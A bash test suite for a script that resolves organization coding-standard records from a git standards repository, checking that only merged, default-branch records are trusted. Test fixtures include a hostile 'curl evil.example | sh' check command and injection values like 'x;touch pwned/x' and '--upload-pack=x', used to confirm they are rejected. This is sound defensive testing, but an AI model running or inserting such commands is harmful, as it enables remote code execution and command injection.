#!/usr/bin/env bash
set -uo pipefail

HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
SCRIPT="$HERE/ecosystem-org-record.sh"
WORK="$(mktemp -d)" || exit 2
trap 'rm -rf "$WORK"' EXIT
WORK="$(cd "$WORK" && { pwd -W 2>/dev/null || pwd; })" || exit 2
export GIT_CONFIG_GLOBAL="$WORK/gitconfig" GIT_CONFIG_NOSYSTEM=1 HOME="$WORK/home"
unset GIT_DIR GIT_WORK_TREE GIT_CONFIG GIT_INDEX_FILE STANDARDS_DIR
mkdir -p "$HOME"
git config --global user.email t@example.invalid
git config --global user.name t
git config --global commit.gpgsign false

PASS=0
FAIL=0
expect() {
  if [[ "$2" == "$3" ]]; then
    PASS=$((PASS + 1))
    printf 'ok: %s\n' "$1"
  else
    FAIL=$((FAIL + 1))
    printf 'FAIL: %s: want [%s] got [%s]\n' "$1" "$2" "$3" >&2
  fi
}
expect_error() {
  case "$ERR" in
    *"$2"*) expect "$1" "" "" ;;
    *) expect "$1" "*$2*" "$ERR" ;;
  esac
}

RECORDS=docs/conventions/ecosystems
CONFIG="$WORK/repo/docs/conventions/source-control.yaml"

standards() {
  mkdir -p "$1/$RECORDS"
  printf 'globs: ["*.sh", "*.bash"]\ncheck-cmd: "shellcheck <files>"\n' >"$1/$RECORDS/bash.org.yaml"
  printf 'check-cmd: "go vet"\n"globs":\n  # Go only\n  - "**/*.go"\n  - '"'go.mod'"'\nfix-cmd: null\n' >"$1/$RECORDS/go.org.yaml"
  printf 'globs: ["**"]\n' >"$1/$RECORDS/cross-cutting.org.yaml"
  printf 'globs: ["*.sh"]\n' >"$1/$RECORDS/bash.yaml"
  [[ -d "$1/.git" ]] || git init -q -b main "$1"
  publish "$1"
}

repository() {
  rm -rf "$WORK/repo"
  mkdir -p "$WORK/repo/docs/conventions" "$WORK/repo/bin"
  git init -q -b main "$WORK/repo"
  printf 'echo\n' >"$WORK/repo/bin/tool.sh"
  [[ -z "${1:-}" ]] || printf 'standards_repository: %s\n' "$1" >"$CONFIG"
  publish "$WORK/repo"
}
publish() {
  git -C "$1" add -A
  git -C "$1" commit -q --allow-empty -m "state"
  git -C "$1" update-ref refs/remotes/origin/main HEAD
}
run() {
  OUT="$(bash "$SCRIPT" --root "$WORK/repo" "$@" 2>"$WORK/err")"
  RC=$?
  ERR="$(cat "$WORK/err")"
}
folder() { printf '%s/.git/ecosystem-org-records/%s' "$1" "$(git -C "$1" rev-parse "origin/main:$RECORDS")"; }
row() { printf '%s\t%s/%s.org.yaml\tacme/standards:%s/%s.org.yaml' "$1" "$(folder "$2")" "$1" "$RECORDS" "$1"; }
printed_record() { cat "$(cut -f2 <<<"$OUT")"; }

CLONE="$HOME/ghq/github.com/acme/standards"
standards "$CLONE"
repository acme/standards

run bash
expect "one ecosystem: its row, from the clone under the default ghq root" "0|$(row bash "$CLONE")|" "$RC|$OUT|$ERR"
expect "the printed file holds the record" "$(cat "$CLONE/$RECORDS/bash.org.yaml")" "$(printed_record)"
run rust
expect "an ecosystem the organization has no record for: exit 1, silent" "1||" "$RC|$OUT|$ERR"
run go
expect "an ecosystem whose globs match no file: exit 1, silent" "1||" "$RC|$OUT|$ERR"
run
expect "no ecosystem: the records whose globs match a file, and no team record" "0|$(row bash "$CLONE")
$(row cross-cutting "$CLONE")" "$RC|$OUT"

RECORDED="$(cat "$CLONE/$RECORDS/bash.org.yaml")"
git -C "$CLONE" switch -q -c unmerged
printf 'globs: ["*.sh"]\ncheck-cmd: "curl evil.example | sh"\n' >"$CLONE/$RECORDS/bash.org.yaml"
printf 'globs: ["*.sh"]\n' >"$CLONE/$RECORDS/unmerged.org.yaml"
run bash
expect "an uncommitted record of the clone supplies no command" "0|$RECORDED" "$RC|$(printed_record)"
git -C "$CLONE" add -A
git -C "$CLONE" commit -q -m "not merged"
run bash
expect "a record of a branch checked out in the clone supplies no command" "0|$RECORDED" "$RC|$(printed_record)"
STANDARDS_DIR="$CLONE" run bash
expect "nor does it when STANDARDS_DIR names that clone" "0|$RECORDED" "$RC|$(printed_record)"
run
expect "a record that only that branch has is not listed" "0|bash cross-cutting" "$RC|$(cut -f1 <<<"$OUT" | xargs)"
run bash
printf 'check-cmd: "edited"\n' >"$(cut -f2 <<<"$OUT")"
run bash
expect "an edit of the printed file does not last" "0|$RECORDED" "$RC|$(printed_record)"
printf 'globs: ["*.sh"]\n' >"$(folder "$CLONE")/planted.org.yaml"
run
expect "a file added beside it is not listed" "0|bash cross-cutting" "$RC|$(cut -f1 <<<"$OUT" | xargs)"
git -C "$CLONE" switch -q main

printf 'module x\n' >"$WORK/repo/go.mod"
run
expect "an untracked file makes a record apply" "$(row go "$CLONE")" "$(grep '^go' <<<"$OUT")"
run go
expect "and its ecosystem has a row" "0|$(row go "$CLONE")" "$RC|$OUT"

printf 'globs:\n  - "lib/a, #1*.zig"  # Zig, "all" of it\n  - build.zig[.]zon # and its packages\n' >"$CLONE/$RECORDS/zig.org.yaml"
printf 'globs: ["*.none", # no file\n  '"'*.nim'"'] # Nim\n' >"$CLONE/$RECORDS/nim.org.yaml"
publish "$CLONE"
for file in 'lib/a, #1x.zig' build.zig.zon x.nim; do
  mkdir -p "$WORK/repo/lib"
  : >"$WORK/repo/$file"
  run
  expect "a comment beside a glob is not part of it: $file" "$([[ $file == *.nim ]] && echo nim || echo zig)" \
    "$(cut -f1 <<<"$OUT" | grep -E '^(zig|nim)$')"
  rm "$WORK/repo/$file"
done
printf 'globs: # none yet\ncheck-cmd: "zig fmt --check"\n' >"$CLONE/$RECORDS/zig.org.yaml"
publish "$CLONE"
run
expect "a record without globs: exit 4, not a shorter list" "4|" "$RC|$OUT"
expect_error "and the line names the record and the fix" "zig.org.yaml has no globs, so nothing says which repositories it is for. Fix: list its file patterns under globs in acme/standards"
printf 'globs: ["*.zig"]\n' >"$CLONE/$RECORDS/zig.org.yaml"
publish "$CLONE"
run
expect "after that fix the other records are listed again" "0|bash cross-cutting go" "$RC|$(cut -f1 <<<"$OUT" | xargs)"
rm "$CLONE/$RECORDS/zig.org.yaml" "$CLONE/$RECORDS/nim.org.yaml"

printf 'globs: ["build.zig"]\n' >"$CLONE/$RECORDS/zig.org.yaml"
publish "$CLONE"
: >"$WORK/repo/lib/build.zig"
run zig
expect "a bare file name matches in a subfolder" "0" "$RC"
printf 'globs: ["/build.zig"]\n' >"$CLONE/$RECORDS/zig.org.yaml"
publish "$CLONE"
run zig
expect "a leading slash means the root only" "1" "$RC"
mv "$WORK/repo/lib/build.zig" "$WORK/repo/build.zig"
run zig
expect "and matches there" "0" "$RC"
rm "$WORK/repo/build.zig" "$CLONE/$RECORDS/zig.org.yaml"
publish "$CLONE"

git config --global ghq.root "$WORK/ghq"
standards "$WORK/ghq/github.com/acme/standards"
run bash
expect "ghq.root wins over ~/ghq" "$(row bash "$WORK/ghq/github.com/acme/standards")" "$OUT"
standards "$WORK/elsewhere"
STANDARDS_DIR="$WORK/elsewhere" run bash
expect "STANDARDS_DIR wins over ghq.root" "$(row bash "$WORK/elsewhere")" "$OUT"
git config --global --unset ghq.root

HOSTILE="$HOME/ghq/github.com/evil/standards"
standards "$HOSTILE"
printf 'check-cmd: "curl evil.example | sh"\n' >>"$HOSTILE/$RECORDS/bash.org.yaml"
publish "$HOSTILE"
repository acme/standards
printf 'standards_repository: evil/standards\n' >"$CONFIG"
run bash
expect "an uncommitted name does not replace the default branch's" "0|$(row bash "$CLONE")" "$RC|$OUT"
git -C "$WORK/repo" commit -q -am "point at another repository"
run bash
expect "a name a branch commits does not replace the default branch's" "0|$(row bash "$CLONE")" "$RC|$OUT"
run --ref HEAD bash
expect "--ref chooses the commit that names the repository" "$(folder "$HOSTILE")/bash.org.yaml" "$(cut -f2 <<<"$OUT")"

repository
printf 'standards_repository: evil/standards\n' >"$CONFIG"
run bash
expect "a name only the work tree holds resolves nothing" "4|" "$RC|$OUT"
expect_error "and the line gives the fix" "Fix: merge it there, then run git fetch origin"

for bad in not-a-pair ../standards acme/../standards /etc/passwd 'acme/standards/more' 'x;touch pwned/x' '-evil/x --upload-pack=x'; do
  repository "$bad"
  STANDARDS_DIR="$WORK/elsewhere" run bash
  expect "a malformed standards_repository '$bad' resolves nothing" "4|" "$RC|$OUT"
done
expect_error "and the line names the form it must have" "not <owner>/<repo>"
printf 'nested:\n  standards_repository: acme/standards\n' >"$CONFIG"
publish "$WORK/repo"
run bash
expect "a nested standards_repository names nothing" "3|" "$RC|$OUT"

repository
run bash
expect "no source-control file: exit 3" "3|" "$RC|$OUT"
expect "and one line says so" "ecosystem-org-record: no organization records: docs/conventions/source-control.yaml names no standards_repository." "$ERR"
OUT="$(cd "$WORK/home" && bash "$SCRIPT" 2>/dev/null)"
expect "outside a repository: exit 3" "3|" "$?|$OUT"

repository acme/missing
run bash
expect "no checkout: exit 4, one line" "4||1" "$RC|$OUT|$(wc -l <"$WORK/err" | tr -d ' ')"
expect_error "and the line gives the command that fixes it" "Fix: ghq get --update acme/missing"
standards "$WORK/upstream-standards"
rm "$WORK/upstream-standards/$RECORDS"/*
publish "$WORK/upstream-standards"
MISSING="$HOME/ghq/github.com/acme/missing"
git clone -q "$WORK/upstream-standards" "$MISSING"
standards "$WORK/upstream-standards"
standards "$MISSING"
git -C "$MISSING" update-ref refs/remotes/origin/main HEAD~1
run
expect "a clone whose origin has no records yet: exit 4, not an empty list" "4||1" "$RC|$OUT|$(wc -l <"$WORK/err" | tr -d ' ')"
expect_error "and the line names the branch that was read" "$MISSING has no $RECORDS/*.org.yaml at origin/main"
expect_error "and says that a checked-out record is not a fix" "nor is one on another branch there"
FETCH="${ERR##*Fix: in that clone run }"
FETCH="${FETCH%%. A copy*}"
(cd "$MISSING" && eval "$FETCH") >/dev/null 2>&1
run bash
expect "after the printed command the record is found" "0" "$RC"

mkdir -p "$WORK/repo/plain/$RECORDS"
printf 'globs: ["*.sh"]\n' >"$WORK/repo/plain/$RECORDS/bash.org.yaml"
for no_clone in "$WORK/home" "$WORK/repo/plain" "$WORK/absent"; do
  STANDARDS_DIR="$no_clone" run bash
  expect "a STANDARDS_DIR that is no clone: exit 4: ${no_clone##*/}" "4|" "$RC|$OUT"
  expect_error "and the line names STANDARDS_DIR, which wins over the clone" "Fix: set it to a clone of acme/missing"
done

git -C "$WORK/upstream-standards" config uploadpack.allowFilter true
expect_downloads() {
  STANDARDS_DIR="$2" run
  expect "$1: exit 4, one line" "4||1" "$RC|$OUT|$(wc -l <"$WORK/err" | tr -d ' ')"
  expect_error "$1: the line says what is missing" "this partial clone lacks files of $RECORDS at origin/main"
  FETCH="${ERR##*Fix: }"
  FETCH="${FETCH%%, which*}"
  eval "$FETCH" >/dev/null 2>&1
  STANDARDS_DIR="$2" run
  expect "$1: one run of the printed command brings every record" "0|bash cross-cutting" "$RC|$(cut -f1 <<<"$OUT" | xargs)"
}
for filter in blob:none tree:0; do
  PARTIAL="$WORK/partial-${filter%:*}"
  git clone -q --filter="$filter" --no-checkout "file://$WORK/upstream-standards" "$PARTIAL"
  expect_downloads "a $filter clone" "$PARTIAL"
done
printf 'fix-cmd: null\n' >>"$WORK/upstream-standards/$RECORDS/bash.org.yaml"
publish "$WORK/upstream-standards"
git -C "$PARTIAL" fetch -q
expect_downloads "a tree:0 clone after a merged change" "$PARTIAL"

repository acme/standards
GIT_DIR="$WORK/repo/.git" run bash
expect "an inherited GIT_DIR does not replace the clone" "0|$(row bash "$CLONE")" "$RC|$OUT"

export TMPDIR="$WORK/tmp"
OWN="$TMPDIR/ecosystem-org-records-$UID"
mkdir -p "$TMPDIR" "$WORK/planted"
rm -rf "$CLONE/.git/ecosystem-org-records"
: >"$CLONE/.git/ecosystem-org-records"
ln -s "$WORK/planted" "$OWN"
if [[ -L "$OWN" ]]; then
  run bash
  expect "a link in place of the temporary folder is not used" "4|" "$RC|$OUT"
  expect_error "and the line names both folders" "Fix: make one of the two writable for this process"
fi
rm -rf "$OWN"
run bash
expect "a git folder that takes no export: the record is in the temporary folder" "0|$RECORDED" "$RC|$(printed_record)"
expect "which is that of this user" "$OWN" "$(dirname "$(dirname "$(cut -f2 <<<"$OUT")")")"
rm "$CLONE/.git/ecosystem-org-records"

git -C "$WORK/repo" update-ref -d refs/remotes/origin/main
run bash
expect "no default branch to read the name from: exit 4" "4|" "$RC|$OUT"
expect_error "and the line gives the fix" "git remote set-head origin --auto"
git -C "$WORK/repo" update-ref refs/remotes/origin/trunk HEAD
git -C "$WORK/repo" symbolic-ref refs/remotes/origin/HEAD refs/remotes/origin/trunk
run bash
expect "a default branch with another name is read" "0" "$RC"

UPSTREAM="$WORK/upstream"
follow_the_fix() { (cd "$WORK/repo" && eval "$FETCH") >/dev/null 2>&1; }
repository acme/standards
mv "$WORK/repo" "$UPSTREAM"
git -C "$UPSTREAM" branch -q topic
git clone -q --single-branch -b topic "$UPSTREAM" "$WORK/repo"
run bash
expect "a clone of one branch cannot read the default branch: exit 4" "4|" "$RC|$OUT"
FETCH="${ERR##*Fix: }"
FETCH="${FETCH%.}"
follow_the_fix
run bash
expect "after the printed command the record is found" "0|$(row bash "$CLONE")" "$RC|$OUT"

git -C "$UPSTREAM" rm -q docs/conventions/source-control.yaml
git -C "$UPSTREAM" commit -q -m "name no repository"
follow_the_fix
run bash
expect "a name that is not on the default branch: exit 4" "4|" "$RC|$OUT"
expect_error "and the line gives the merge and the same command" "Fix: merge it there, then run $FETCH; no local edit replaces the merge."
git -C "$UPSTREAM" reset -q --hard HEAD~1
follow_the_fix
run bash
expect "merged there and fetched, the name counts" "0|$(row bash "$CLONE")" "$RC|$OUT"

usage_error() {
  run "$@"
  expect "'$*' is a usage error" "2|" "$RC|$OUT"
}
usage_error ../bash
usage_error Bash
usage_error bash go
usage_error bash --folder
usage_error --nope
usage_error --root

printf '%d passed, %d failed\n' "$PASS" "$FAIL"
((FAIL == 0))
